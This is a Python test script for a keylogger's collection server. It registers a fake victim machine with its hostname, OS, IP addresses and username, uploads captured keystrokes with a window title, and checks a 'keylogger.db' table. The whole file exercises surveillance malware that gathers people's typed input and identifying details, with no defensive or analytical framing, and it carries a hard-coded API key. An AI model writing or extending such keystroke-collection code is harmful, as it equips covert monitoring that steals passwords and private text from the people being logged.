import requests

API_KEY = "ccd11ab9f6334a31b060541071af3dd5"
CLIENT_ID = "test-client-001"

# Test registration
print("Testing registration...")
response = requests.post(
    "http://localhost:5000/api/client/register",
    headers={"X-API-Key": API_KEY},
    json={
        "client_id": CLIENT_ID,
        "hostname": "TEST-PC",
        "os_version": "Windows 10",
        "public_ip": "127.0.0.1",
        "private_ip": "127.0.0.1",
        "username": "testuser"
    }
)
print(f"Register: {response.status_code} - {response.json()}")

# Test sending a keystroke
print("\nSending test keystroke...")
response = requests.post(
    "http://localhost:5000/api/client/keystrokes",
    headers={"X-API-Key": API_KEY},
    json={
        "client_id": CLIENT_ID,
        "keystrokes": "Hello World",
        "window_title": "Test Window"
    }
)
print(f"Keystroke: {response.status_code} - {response.json()}")

# Check database
import sqlite3
conn = sqlite3.connect('keylogger.db')
c = conn.cursor()
c.execute('SELECT COUNT(*) FROM keystrokes')
print(f"\nKeystrokes in DB: {c.fetchone()[0]}")
conn.close()